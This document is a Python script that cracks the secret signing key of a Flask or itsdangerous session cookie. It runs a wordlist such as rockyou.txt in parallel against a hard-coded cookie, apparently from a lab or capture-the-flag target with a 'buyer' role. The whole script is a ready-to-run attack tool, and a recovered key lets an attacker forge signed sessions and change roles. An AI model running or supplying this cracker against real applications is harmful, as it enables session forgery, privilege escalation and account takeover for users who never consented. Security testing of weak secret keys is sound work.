import hmac, hashlib, base64, sys, time
from multiprocessing import Pool, cpu_count

COOKIE = "eyJyb2xlIjoiYnV5ZXIiLCJ1c2VyIjoidGVzdGJ1eWVyMSJ9.apkySw._SOaWjbRiDYHIMKiLRQPkEQPXLU"
SALT = b"cookie-session"

parts = COOKIE.rsplit(".", 1)
value_part = parts[0].encode()  # payload.timestamp
sig_b64 = parts[1]
# itsdangerous base64 encoding: urlsafe_b64encode, strip '=' padding
def b64d(s):
    pad = '=' * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + pad)

target_sig = b64d(sig_b64)

def check(password):
    if isinstance(password, str):
        password = password.encode('utf-8', 'surrogateescape')
    derived = hmac.new(password, SALT, hashlib.sha1).digest()
    mac = hmac.new(derived, value_part, hashlib.sha1).digest()
    if hmac.compare_digest(mac, target_sig):
        return password
    return None

def worker(chunk):
    for pw in chunk:
        r = check(pw)
        if r is not None:
            return r
    return None

def chunks(iterable, size):
    buf = []
    for item in iterable:
        buf.append(item)
        if len(buf) >= size:
            yield buf
            buf = []
    if buf:
        yield buf

if __name__ == "__main__":
    wordlist_path = sys.argv[1] if len(sys.argv) > 1 else "rockyou.txt"
    # quick self-sanity: known-wrong password should return None
    assert check("definitely_not_the_key_12345") is None

    start = time.time()
    found = None
    count = 0
    with open(wordlist_path, "rb") as f:
        lines = (line.rstrip(b"\n\r") for line in f)
        with Pool(cpu_count()) as pool:
            for chunk_result in pool.imap_unordered(worker, chunks(lines, 2000), chunksize=1):
                count += 2000
                if chunk_result is not None:
                    found = chunk_result
                    pool.terminate()
                    break
                if count % 200000 < 2000:
                    elapsed = time.time() - start
                    print(f"tried ~{count} in {elapsed:.1f}s ({count/elapsed:.0f}/s)", flush=True)

    if found:
        print("FOUND SECRET KEY:", found)
    else:
        print("Not found in wordlist.")
    print(f"Total time: {time.time()-start:.1f}s, tried ~{count}")
